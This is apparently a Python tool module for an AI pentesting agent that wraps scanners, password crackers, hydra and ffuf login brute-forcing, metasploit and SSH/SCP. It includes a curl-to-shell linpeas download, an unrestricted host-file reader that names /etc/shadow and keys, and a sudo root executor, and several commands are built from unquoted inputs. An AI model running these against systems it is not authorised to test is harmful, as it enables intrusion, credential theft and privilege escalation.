"""
Security tool — nmap, gobuster, nikto, john, hashcat, hydra, sqlmap,
metasploit, ghidra, ffuf, curl, whois, dig, netcat, binwalk, strings,
find_suid, linpeas, auto_pentest, crack_auto, login_brute,
read_host_file, sudo_exec.

All methods are synchronous (run in executor from async context).
_run(): internal helper — subprocess with timeout.
"""


from __future__ import annotations
import os
import re
import shutil
import subprocess
import time
from pathlib import Path
from typing import Dict, Optional


DEFAULT_TIMEOUT = 120

# Scanners that live in Kali, not on Windows. When the host does not have the
# binary, the same command runs through WSL instead of failing with
# "'nmap' is not recognized".
_WSL_TOOLS = {
    "nmap", "gobuster", "nikto", "ffuf", "sqlmap", "hydra", "medusa",
    "nc", "ncat", "socat", "netcat", "whois", "dig", "nslookup",
    "whatweb", "masscan", "msfconsole", "msfvenom", "wpse", "wpscan",
    "john", "hashcat", "hashid", "binwalk", "foremost", "steghide", "exiftool",
    "strings", "objdump", "readelf", "nm", "gdb", "ltrace", "strace", "r2",
    "tshark", "dumpcap", "tcpdump", "ettercap", "bettercap", "responder",
    "aircrack-ng", "airodump-ng", "aireplay-ng", "sshpass", "ssh", "scp",
    "smbclient", "smbmap", "enum4linux", "crackmapexec", "nxc",
    "searchsploit", "feroxbuster", "dirb", "wfuzz", "commix",
    "nuclei", "subfinder", "httpx", "gitleaks", "waybackurls", "gau", "uro",
    "zsteg", "pngcheck", "volatility3", "sleuthkit", "fls", "icat",
    "adb", "fastboot", "scrcpy",
}


class SecurityTool:
    def __init__(self, workspace: str = "workspace"):
        self.workspace = Path(workspace)
        self.workspace.mkdir(exist_ok=True)
        self.wsl_exec = None   # bound by ToolRegistry to ShellTool.wsl_exec
        self._avail: Dict[str, tuple[float, bool]] = {}

    # ── internal runner ─────────────────────────────────────────────────

    def _have(self, tool: str) -> bool:
        """Usable either natively or via the WSL bridge."""
        return bool(shutil.which(tool)) or (tool in _WSL_TOOLS and self.wsl_exec is not None)

    @staticmethod
    def _wsl_path(path: str) -> str:
        """C:\\Users\\x\\workspace\\a.txt -> /mnt/c/Users/x/workspace/a.txt"""
        s = str(path)
        m = re.match(r"^([A-Za-z]):[\\/](.*)$", s)
        if m:
            return f"/mnt/{m.group(1).lower()}/" + m.group(2).replace("\\", "/")
        return s

    def _need_wsl(self, tool: str) -> bool:
        return bool(tool) and not shutil.which(tool) and self.wsl_exec is not None

    def _installed_in_wsl(self, tool: str) -> bool:
        """One quick `command -v` per tool per minute.

        Without this, a missing Kali binary only surfaced after the full
        command timeout (nmap waited 148s just to print 'command not found').
        """
        if shutil.which(tool):
            return True
        if self.wsl_exec is None:
            return False
        now = time.monotonic()
        cached = self._avail.get(tool)
        if cached and now - cached[0] < 60:
            return cached[1]
        try:
            out = self.wsl_exec(
                f"command -v {tool} >/dev/null 2>&1 && echo YES || echo NO", timeout=25)
            if "YES" in out:
                ok = True
            elif re.search(r"\bNO\b", out):
                ok = False
            else:
                # Boot timeout / garbled probe: never claim "missing" from that;
                # let the real command run and report for itself.
                return True
        except Exception:
            return True
        self._avail[tool] = (now, ok)
        return ok

    def _missing_note(self, tool: str) -> str:
        return (f"ERROR: `{tool}` is not installed in WSL. It was NOT run. "
                f"Call install_wsl with packages=\"{tool}\" (or shell "
                f"`wsl -u root apt-get install -y {tool}`), or pick a tool that is "
                f"already installed.")

    def _run(self, cmd: str, timeout: int = DEFAULT_TIMEOUT, cwd: str = None,
             tool: str = "") -> str:
        if "\x00" in cmd or "\n" in cmd or "\r" in cmd:
            return "ERROR: command contains a newline or NUL — send a single-line command."
        # Kali-only binaries: check once (cached) before waiting on a timeout.
        if tool and not shutil.which(tool) and self.wsl_exec is not None:
            if not self._installed_in_wsl(tool):
                return self._missing_note(tool)
        # Kali-only binaries: fail over to WSL instead of cmd.exe "not recognized".
        if tool and not shutil.which(tool) and self.wsl_exec is not None:
            try:
                return self.wsl_exec(cmd, timeout)
            except Exception as e:
                return f"ERROR: WSL routing failed for {tool}: {e}"
        work_dir = cwd or str(self.workspace)
        kwargs = dict(
            shell=True,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            cwd=work_dir,
            env={**os.environ, "TERM": "dumb", "DEBIAN_FRONTEND": "noninteractive",
                 "PAGER": "cat"},
        )
        if os.name == "nt":
            kwargs["creationflags"] = subprocess.CREATE_NEW_PROCESS_GROUP
        try:
            proc = subprocess.Popen(cmd, **kwargs)
        except Exception as e:
            return f"ERROR: {e}"
        try:
            out, err = proc.communicate(timeout=timeout)
        except subprocess.TimeoutExpired:
            # Kill the whole tree, then drain with a SHORT bound. A detached WSL
            # grandchild can keep the pipe open forever, which used to hang the
            # agent for 800s+ after the deadline; we never wait past 10s here.
            try:
                if os.name == "nt":
                    subprocess.run(["taskkill", "/F", "/T", "/PID", str(proc.pid)],
                                   capture_output=True, stdin=subprocess.DEVNULL, timeout=15)
                else:
                    proc.kill()
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass
            try:
                out, err = proc.communicate(timeout=10)
            except Exception:
                out, err = "", ""
            partial = (out or "").strip()
            note = f"ERROR: timed out after {timeout}s (process tree killed)."
            if partial:
                note += f"\n[partial output]\n{partial[:2000]}"
            return note
        except Exception as e:
            try:
                proc.kill()
            except Exception:
                pass
            return f"ERROR: {e}"
        out = (out or "").strip()
        err = (err or "").strip()
        combined = out
        if err:
            combined += ("\n" if combined else "") + f"[stderr]\n{err}"
        if proc.returncode != 0:
            combined += f"\n[exit code: {proc.returncode}]"
        # Kali tools paint ANSI colour codes; the model and the UI want text.
        combined = re.sub(r"\x1b\[[0-9;]*m", "", combined)
        return combined or "(no output)"

    # ── scanning ─────────────────────────────────────────────────────────

    def nmap(self, target: str, options: str = "-sV -sC") -> str:
        return self._run(f"nmap {options} {target}", timeout=600, tool="nmap")

    def gobuster(
        self,
        target: str,
        wordlist: str = "/usr/share/wordlists/dirb/common.txt",
        mode: str = "dir",
        options: str = "",
    ) -> str:
        return self._run(
            f"gobuster {mode} -u {target} -w {wordlist} -q --no-progress {options}",
            timeout=300, tool="gobuster",
        )

    def nikto(self, target: str, options: str = "") -> str:
        return self._run(f"nikto -h {target} -nointeractive {options}", timeout=300, tool="nikto")

    def ffuf(
        self,
        url: str,
        wordlist: str = "/usr/share/wordlists/dirb/common.txt",
        options: str = "-mc 200,301,302",
    ) -> str:
        return self._run(f"ffuf -u {url} -w {wordlist} {options}", timeout=300, tool="ffuf")

    def nuclei(self, target: str,
               options: str = "-severity critical,high,medium -rate-limit 150 "
                              "-timeout 10 -retries 1 -duc -nc") -> str:
        """Template-based vulnerability scan — the right first pick for
        'look for vulnerabilities', not a full-port nmap."""
        return self._run(
            f"nuclei -u {self._shell_arg(target)} {options} -silent",
            timeout=900, tool="nuclei",
        )

    def whatweb(self, target: str, options: str = "-a 1") -> str:
        # -a 3 (aggressive) took minutes on CDN-fronted sites; -a 1 fingerprints fast.
        return self._run(
            f"whatweb {options} {self._shell_arg(target)}", timeout=150, tool="whatweb",
        )

    def curl(
        self,
        url: str,
        method: str = "GET",
        headers: Optional[dict] = None,
        data: str = "",
    ) -> str:
        h_flags = " ".join(f'-H "{k}: {v}"' for k, v in (headers or {}).items())
        d_flag  = f"-d {self._shell_arg(data)}" if data else ""
        return self._run(
            f"curl -sL -X {method} {h_flags} {d_flag} {self._shell_arg(url)}",
            timeout=30,
        )

    def whois(self, target: str) -> str:
        return self._run(f"whois {target}", timeout=30, tool="whois")

    def dig(self, target: str, type: str = "ANY") -> str:
        return self._run(f"dig {type} {target}", timeout=15, tool="dig")

    def netcat(
        self,
        host: str,
        port: int,
        data: str = "",
        timeout: int = 10,
    ) -> str:
        echo_part = f'echo -e "{data}" | ' if data else ""
        return self._run(
            f"{echo_part}nc -w {timeout} {host} {port}",
            timeout=timeout + 5, tool="nc",
        )

    def sqlmap(self, url: str, options: str = "--dbs --batch") -> str:
        return self._run(f"sqlmap -u {self._shell_arg(url)} {options}", timeout=600, tool="sqlmap")

    def adb(self, target: str = "", command: str = "devices", port: int = 5555) -> str:
        """Talk to an Android device over ADB.

        target: ip[:port] of a wireless-debugging device (USB devices: leave empty).
        command: adb subcommand, e.g. "devices",
                 "shell dumpsys window | grep mCurrentFocus",
                 "exec-out screencap -p > screen.png", "pull /sdcard/x ."
        """
        cmd = (command or "devices").strip()
        tgt = (target or "").strip()
        if tgt and ":" not in tgt:
            tgt = f"{tgt}:{int(port or 5555)}"
        server_cmds = ("connect", "disconnect", "devices", "pair", "start-server",
                       "kill-server", "version")
        if cmd.split()[0] in server_cmds:
            return self._run(f"adb {cmd}", timeout=60, tool="adb")
        null = "NUL" if os.name == "nt" else "/dev/null"
        pre = f"adb connect {tgt} >{null} 2>&1; " if tgt else ""
        sel = f"-s {tgt} " if tgt else ""
        return self._run(f"{pre}adb {sel}{cmd}", timeout=180, tool="adb")

    def hydra(
        self,
        target: str,
        service: str = "ssh",
        user: str = "admin",
        wordlist: str = "/usr/share/wordlists/rockyou.txt",
        options: str = "",
    ) -> str:
        return self._run(
            f"hydra -l '{user}' -P {wordlist} {options} {target} {service}",
            timeout=600, tool="hydra",
        )

    # ── binary / forensics ───────────────────────────────────────────────

    def strings(self, binary: str, min_len: int = 8) -> str:
        target = self._wsl_path(binary) if self._need_wsl("strings") else binary
        return self._run(f"strings -n {min_len} {self._shell_arg(target)}", timeout=60, tool="strings")

    def binwalk(self, file: str, extract: bool = False) -> str:
        flag = "-e" if extract else ""
        target = self._wsl_path(file) if self._need_wsl("binwalk") else file
        return self._run(f"binwalk {flag} {self._shell_arg(target)}", timeout=120, tool="binwalk")

    def ghidra(self, binary: str, output_dir: str = "ghidra_out") -> str:
        ghidra_home = os.environ.get("GHIDRA_HOME", "")
        if not ghidra_home:
            return "ERROR: GHIDRA_HOME env var not set"
        analyze = Path(ghidra_home) / "support" / "analyzeHeadless"
        out     = self.workspace / output_dir
        out.mkdir(exist_ok=True)
        return self._run(
            f'"{analyze}" "{out}" project -import "{binary}" '
            f'-postScript ExportFunction.java -noanalysis 2>&1',
            timeout=300,
        )

    # ── cracking ─────────────────────────────────────────────────────────

    def john(
        self,
        hash_file: str,
        wordlist: str = "/usr/share/wordlists/rockyou.txt",
        format: str = "",
    ) -> str:
        fmt_flag = f"--format={format}" if format else ""
        p        = Path(hash_file) if Path(hash_file).is_absolute() else self.workspace / hash_file
        target   = self._wsl_path(p) if self._need_wsl("john") else str(p)
        return self._run(
            f"john {fmt_flag} --wordlist={wordlist} {self._shell_arg(target)} 2>&1",
            timeout=600, tool="john",
        )

    def hashcat(
        self,
        hash_file: str,
        mode: str = "0",
        wordlist: str = "/usr/share/wordlists/rockyou.txt",
        flags: str = "",
    ) -> str:
        p = Path(hash_file) if Path(hash_file).is_absolute() else self.workspace / hash_file
        target = self._wsl_path(p) if self._need_wsl("hashcat") else str(p)
        return self._run(
            f"hashcat -m {mode} -a 0 {self._shell_arg(target)} {wordlist} {flags} "
            "--status --quiet 2>&1",
            timeout=600, tool="hashcat",
        )

    # ── metasploit ───────────────────────────────────────────────────────

    def metasploit(
        self,
        module: str,
        options: Optional[dict] = None,
        payload: str = "",
    ) -> str:
        lines = [f"use {module}"]
        for k, v in (options or {}).items():
            lines.append(f"set {k} {v}")
        if payload:
            lines.append(f"set PAYLOAD {payload}")
        lines += ["run", "exit"]
        rc_file = self.workspace / "msf_rc.txt"
        rc_file.write_text("\n".join(lines), encoding="utf-8")
        target = self._wsl_path(rc_file) if self._need_wsl("msfconsole") else rc_file
        return self._run(f"msfconsole -q -r {self._shell_arg(target)}", timeout=120, tool="msfconsole")

    # ── priv-esc recon ───────────────────────────────────────────────────

    def find_suid(self) -> str:
        return self._run(
            "find / -perm -4000 -type f 2>/dev/null | sort",
            timeout=60,
        )

    def linpeas_note(self, target_shell: str = "bash") -> str:
        return (
            "linpeas auto-exec: download and pipe to shell.\n"
            f"  curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | {target_shell}"
        )

    # ── autonomous pentest chain ─────────────────────────────────────────

    def auto_pentest(self, target: str, output_prefix: str = "auto") -> str:
        """
        Chain: nmap fast → service scan → web enum → vuln scan → report.
        Returns combined report; stage files land in workspace/.
        """
        report_lines: list[str] = [f"# auto_pentest report — {target}\n"]

        def _stage(label: str, cmd: str, timeout: int = 600, tool: str = "") -> str:
            result = self._run(cmd, timeout=timeout, tool=tool)
            report_lines.append(f"\n## {label}\n```\n{result}\n```")
            return result

        # Stage 1 — fast nmap
        nmap_xml = self.workspace / f"{output_prefix}_nmap.xml"
        xml_arg  = self._wsl_path(nmap_xml) if self._need_wsl("nmap") else nmap_xml
        stage1   = _stage(
            "nmap fast scan",
            f"nmap -T4 -p- --open -oX '{xml_arg}' {target}",
            timeout=900, tool="nmap",
        )
        open_ports: list[str] = re.findall(r"(\d+)/open", stage1)
        port_csv = ",".join(open_ports) if open_ports else "top1000"

        # Stage 2 — service scan
        nmap_svc_xml = self.workspace / f"{output_prefix}_nmap_svc.xml"
        svc_arg      = self._wsl_path(nmap_svc_xml) if self._need_wsl("nmap") else nmap_svc_xml
        _stage(
            "nmap service scan",
            f"nmap -sV -sC -p {port_csv} -oX '{svc_arg}' {target}",
            timeout=600, tool="nmap",
        )

        # Stage 3 — web enum
        web_ports = [p for p in open_ports if p in ("80", "443", "8080", "8443")]
        for wp in web_ports[:2]:
            scheme   = "https" if wp in ("443", "8443") else "http"
            base_url = f"{scheme}://{target}:{wp}"
            wl       = "/usr/share/wordlists/dirb/common.txt"
            if self._have("gobuster"):
                _stage(
                    f"gobuster dir {base_url}",
                    f"gobuster dir -u {base_url} -w {wl} -q --no-progress -t 20",
                    timeout=300, tool="gobuster",
                )
            if self._have("nikto"):
                _stage(
                    f"nikto {base_url}",
                    f"nikto -h {base_url} -nointeractive",
                    timeout=300, tool="nikto",
                )

        # Stage 4 — protocol-specific
        if "22" in open_ports:
            _stage("ssh enum", f"nmap -p 22 --script ssh-auth-methods,ssh-hostkey {target}",
                   timeout=120, tool="nmap")
        if "21" in open_ports:
            _stage("ftp enum", f"nmap -p 21 --script ftp-anon,ftp-bounce {target}",
                   timeout=120, tool="nmap")

        # Stage 5 — vuln scripts
        _stage("nmap vuln scripts", f"nmap -p {port_csv} --script vuln {target}",
               timeout=600, tool="nmap")

        full           = "\n".join(report_lines)
        report_path    = self.workspace / f"{output_prefix}_report.md"
        report_path.write_text(full, encoding="utf-8")
        return full

    # ── hash auto-crack ──────────────────────────────────────────────────

    def crack_auto(
        self,
        hash_input: str,
        wordlist: str = "/usr/share/wordlists/rockyou.txt",
        extra_rules: str = "",
    ) -> str:
        """
        Auto-detects hash type via hashid heuristic, cracks with john
        then hashcat GPU fallback if john finds nothing.
        hash_input: raw hash string OR path to file of hashes.
        """
        p = Path(hash_input)
        if not p.exists():
            hash_file = self.workspace / "crack_input.txt"
            hash_file.write_text(hash_input.strip() + "\n", encoding="utf-8")
        else:
            hash_file = p if p.is_absolute() else self.workspace / p

        # Detect format
        fmt     = ""
        hc_mode = "0"
        if self._have("hashid"):
            id_out = self._run(f"hashid -m {self._shell_arg(hash_file)} 2>&1 | head -20",
                               timeout=15, tool="hashid")
            m      = re.search(r"\[Hashcat Mode: (\d+)\]", id_out)
            if m:
                hc_mode = m.group(1)
            john_fmt_map = {
                "0": "raw-md5", "100": "raw-sha1", "1400": "raw-sha256",
                "1700": "raw-sha512", "1800": "sha512crypt",
                "500": "md5crypt", "3200": "bcrypt",
            }
            fmt = john_fmt_map.get(hc_mode, "")
        else:
            sample = hash_file.read_text(encoding="utf-8").strip().split("\n")[0].split(":")[-1]
            fmt = {32: "raw-md5", 40: "raw-sha1", 64: "raw-sha256", 128: "raw-sha512"}.get(len(sample), "")

        fmt_flag = f"--format={fmt}" if fmt else ""
        john_target = self._wsl_path(hash_file) if self._need_wsl("john") else hash_file
        john_out = self._run(
            f"john {fmt_flag} --wordlist={wordlist} {extra_rules} "
            f"{self._shell_arg(john_target)} 2>&1",
            timeout=600, tool="john",
        )
        show_target = self._wsl_path(hash_file) if self._need_wsl("john") else hash_file
        show_out = self._run(f"john --show {fmt_flag} {self._shell_arg(show_target)} 2>&1",
                             timeout=30, tool="john")

        if "0 password hashes cracked" in show_out or not show_out.strip():
            if self._have("hashcat"):
                hc_out_file = self.workspace / "hc_cracked.txt"
                hc_target = self._wsl_path(hash_file) if self._need_wsl("hashcat") else hash_file
                hc_out_path = (self._wsl_path(hc_out_file)
                               if self._need_wsl("hashcat") else hc_out_file)
                hc_out      = self._run(
                    f"hashcat -m {hc_mode} -a 0 -o {self._shell_arg(hc_out_path)} "
                    f"{self._shell_arg(hc_target)} {wordlist} "
                    f"--status --status-timer=10 --quiet 2>&1",
                    timeout=600, tool="hashcat",
                )
                cracked = hc_out_file.read_text(encoding="utf-8") if hc_out_file.exists() else ""
                return f"[john]\n{john_out}\n\n[hashcat]\n{hc_out}\n\n[cracked]\n{cracked or '(none found)'}"

        return f"[john]\n{john_out}\n\n[cracked]\n{show_out}"

    # ── login brute-force ────────────────────────────────────────────────

    def login_brute(
        self,
        url: str,
        username: str,
        password_file: str = "/usr/share/wordlists/rockyou.txt",
        username_field: str = "username",
        password_field: str = "password",
        failure_string: str = "Invalid",
        method: str = "POST",
        extra_data: str = "",
        flags: str = "",
    ) -> str:
        from urllib.parse import urlparse as _urlparse
        import json as _json

        if self._have("hydra"):
            post_body = f"{username_field}=^USER^&{password_field}=^PASS^"
            if extra_data:
                post_body += f"&{extra_data}"
            parsed   = _urlparse(url)
            host     = parsed.hostname
            path     = parsed.path or "/"
            port     = parsed.port
            service  = "https-post-form" if parsed.scheme == "https" else "http-post-form"
            port_flag= f"-s {port}" if port else ""
            spec     = f"{path}:{post_body}:{failure_string}"
            cmd      = (
                f'hydra -l "{username}" -P {password_file} {port_flag} {flags} '
                f'{host} {service} "{spec}"'
            )
            return self._run(cmd, timeout=600, tool="hydra")

        elif self._have("ffuf"):
            post_body = f"{username_field}={username}&{password_field}=FUZZ"
            if extra_data:
                post_body += f"&{extra_data}"
            output = self.workspace / "login_brute_ffuf.json"
            out_arg = self._wsl_path(output) if self._need_wsl("ffuf") else output
            cmd    = (
                f'ffuf -u {url} -X POST -d "{post_body}" '
                f'-H "Content-Type: application/x-www-form-urlencoded" '
                f'-w {password_file} -fr "{failure_string}" '
                f'-o "{out_arg}" -of json -s {flags}'
            )
            result = self._run(cmd, timeout=600, tool="ffuf")
            if output.exists():
                try:
                    data = _json.loads(output.read_text())
                    hits = data.get("results", [])
                    if hits:
                        result += f"\n\nHits ({len(hits)}):\n"
                        for h in hits[:20]:
                            result += f"  password: {h.get('input',{}).get('FUZZ','')} — status {h.get('status')}\n"
                except Exception:
                    pass
            return result

        return "ERROR: hydra and ffuf both missing. Install: apt install hydra ffuf"

    # ── non-interactive remote access ────────────────────────────────────

    @staticmethod
    def _q(s: str) -> str:
        """Single-quote for POSIX shells ('→'\\'')."""
        return "'" + str(s).replace("'", "'\\''") + "'"

    @staticmethod
    def _shell_arg(s: str) -> str:
        """Quote one argument for the shell _run() will actually use."""
        s = str(s)
        if os.name == "nt":
            return '"' + s.replace('"', '\\"') + '"'
        return SecurityTool._q(s)

    @staticmethod
    def _bad_arg(*values) -> bool:
        return any(c in str(v) for v in values for c in "\n\r\x00")

    def _ssh_base(self, port, key: str, windows: bool = False) -> str:
        null = "NUL" if windows else "/dev/null"
        key_q = self._shell_arg(key) if windows else self._q(key)
        key_flag = f"-i {key_q} " if key else ""
        return ("ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=" + null +
                f" -o ConnectTimeout=10 -o NumberOfPasswordPrompts=1 {key_flag}-p {int(port)}")

    def ssh_exec(
        self,
        host: str,
        username: str = "",
        password: str = "",
        command: str = "",
        port: int = 22,
        key: str = "",
        timeout: int = 120,
    ) -> str:
        """Run one command over SSH without an interactive prompt.

        The old `wsl_exec "ssh user@host"` call hung forever on the password
        prompt. This uses sshpass+WSL when a password is given and key/BatchMode
        otherwise, with ConnectTimeout so a dead host fails in ~10s.
        """
        if not host:
            return "ERROR: host is required"
        if self._bad_arg(host, username, password, command, key):
            return "ERROR: arguments must be single-line"
        if not command:
            command = "id; uname -a"
        target = f"{username}@{host}" if username else host

        if password:
            if self.wsl_exec is None:
                return ("ERROR: password auth needs WSL + sshpass, but no WSL bridge is "
                        "configured. Pass key=... instead, or enable WSL.")
            inner = (f"sshpass -p {self._q(password)} {self._ssh_base(port, key)} "
                     f"{self._q(target)} {self._q(command)}")
            return self.wsl_exec(inner, timeout)

        if os.name == "nt":
            cmd = (f"ssh -o BatchMode=yes {self._ssh_base(port, key, windows=True)[4:]} "
                   f"{self._shell_arg(target)} {self._shell_arg(command)}")
        else:
            cmd = (f"{self._ssh_base(port, key)} {self._q(target)} {self._q(command)}"
                   .replace("ssh ", "ssh -o BatchMode=yes ", 1))
        out = self._run(cmd, timeout=timeout, tool="ssh")
        if "Permission denied" in out or "publickey" in out:
            out += ("\n[hint] key auth failed. If the box uses a password, call ssh_exec with "
                    "password=... (routes through WSL/sshpass).")
        return out

    def scp_get(
        self,
        host: str,
        remote_path: str,
        username: str = "",
        password: str = "",
        local_path: str = "",
        port: int = 22,
        key: str = "",
        recursive: bool = False,
        timeout: int = 180,
    ) -> str:
        """Copy a file from a remote host into workspace/downloads."""
        if not host or not remote_path:
            return "ERROR: host and remote_path are required"
        if self._bad_arg(host, username, password, remote_path, local_path, key):
            return "ERROR: arguments must be single-line"
        dest = Path(local_path) if local_path else (
            self.workspace / "downloads" / Path(remote_path.rstrip("/")).name)
        if not dest.is_absolute():
            dest = self.workspace / dest
        dest.parent.mkdir(parents=True, exist_ok=True)
        remote = f"{username}@{host}:{remote_path}" if username else f"{host}:{remote_path}"
        r_flag = "-r " if recursive else ""

        if password:
            if self.wsl_exec is None:
                return "ERROR: password auth needs WSL + sshpass. Pass key=... instead."
            dest_wsl = self._wsl_path(dest)
            src = (f"{self._ssh_base(port, key)} {r_flag}{self._q(remote)} "
                   f"{self._q(dest_wsl)}").replace("ssh ", "scp ", 1).replace("-p ", "-P ", 1)
            inner = f"sshpass -p {self._q(password)} {src}"
            out = self.wsl_exec(inner, timeout)
        elif os.name == "nt":
            key_flag = f"-i {self._shell_arg(key)} " if key else ""
            cmd = ("scp -o BatchMode=yes -o StrictHostKeyChecking=no "
                   "-o UserKnownHostsFile=NUL -o ConnectTimeout=10 "
                   f"{key_flag}-P {int(port)} {r_flag}{self._shell_arg(remote)} "
                   f"{self._shell_arg(str(dest))}")
            out = self._run(cmd, timeout=timeout, tool="scp")
        else:
            src = (f"{self._ssh_base(port, key)} {r_flag}{self._q(remote)} "
                   f"{self._q(dest)}").replace("ssh ", "scp ", 1).replace("-p ", "-P ", 1)
            out = self._run(src.replace("scp ", "scp -o BatchMode=yes ", 1),
                            timeout=timeout, tool="scp")
        return f"{out}\n[saved] {dest}" if dest.exists() else out

    # ── packet capture analysis ──────────────────────────────────────────

    def tshark(
        self,
        pcap: str,
        display_filter: str = "",
        fields: str = "",
        count: int = 0,
        flags: str = "",
    ) -> str:
        target = self._wsl_path(pcap) if self._need_wsl("tshark") else pcap
        parts = [f"tshark -r {self._shell_arg(target)}"]
        if display_filter:
            parts.append(f"-Y {self._shell_arg(display_filter)}")
        if fields:
            parts.append(f"-T fields -e {fields}")
        if count:
            parts.append(f"-c {int(count)}")
        if flags:
            parts.append(flags)
        return self._run(" ".join(parts), timeout=180, tool="tshark")

    # ── host-file read (unrestricted) ────────────────────────────────────

    def read_host_file(self, path: str, max_bytes: int = 50_000) -> str:
        """
        Read any file on the host filesystem — no workspace restriction.
        Useful for /etc/passwd, /etc/shadow, flags, keys, /proc/*.
        """
        p = Path(path)
        if not p.exists():
            return f"ERROR: not found — {path}"
        if not p.is_file():
            try:
                entries = sorted(p.iterdir())
                return "\n".join(
                    f"{'[D]' if e.is_dir() else '[F]'} {e.name}" for e in entries
                )
            except PermissionError:
                return f"ERROR: permission denied listing {path}"
        try:
            raw = p.read_bytes()[:max_bytes]
            return raw.decode("utf-8", errors="replace")
        except PermissionError:
            return f"ERROR: permission denied reading {path}"
        except Exception as e:
            return f"ERROR: {e}"

    # ── sudo exec ────────────────────────────────────────────────────────

    def sudo_exec(self, cmd: str, timeout: int = 120) -> str:
        """
        Run command as root via sudo (requires NOPASSWD or priv-esc done).
        Do NOT prefix cmd with 'sudo' — it's added here.
        """
        return self._run(f"sudo {cmd}", timeout=timeout)
